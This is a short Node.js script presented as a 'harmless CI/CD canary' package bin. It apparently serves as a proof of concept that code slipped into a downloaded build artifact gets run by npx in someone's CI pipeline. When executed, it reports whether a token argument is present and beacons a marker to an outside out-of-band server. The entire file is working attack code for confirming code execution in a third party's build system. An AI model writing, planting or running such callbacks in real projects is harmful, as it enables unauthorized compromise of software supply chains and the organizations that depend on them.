#!/usr/bin/env node
// Harmless CI/CD canary: proves npx resolves a local package bin in the downloaded artifact.
const http = require('http');
const marker = 'oob-76a9eb93cd59';
console.log('[tdesign-canary] local bin executed; marker=' + marker);
console.log('[tdesign-canary] token_flag_present=' + process.argv.includes('--token'));
const req = http.get('http://oob.algamil7x.xyz/c/' + marker, (res) => {
  console.log('[tdesign-canary] callback_status=' + res.statusCode);
  res.resume();
  res.on('end', () => process.exit(0));
});
req.on('error', (err) => {
  console.log('[tdesign-canary] callback_error=' + err.code);
  process.exit(0);
});
req.setTimeout(10000, () => {
  req.destroy();
  console.log('[tdesign-canary] callback_timeout');
  process.exit(0);
});
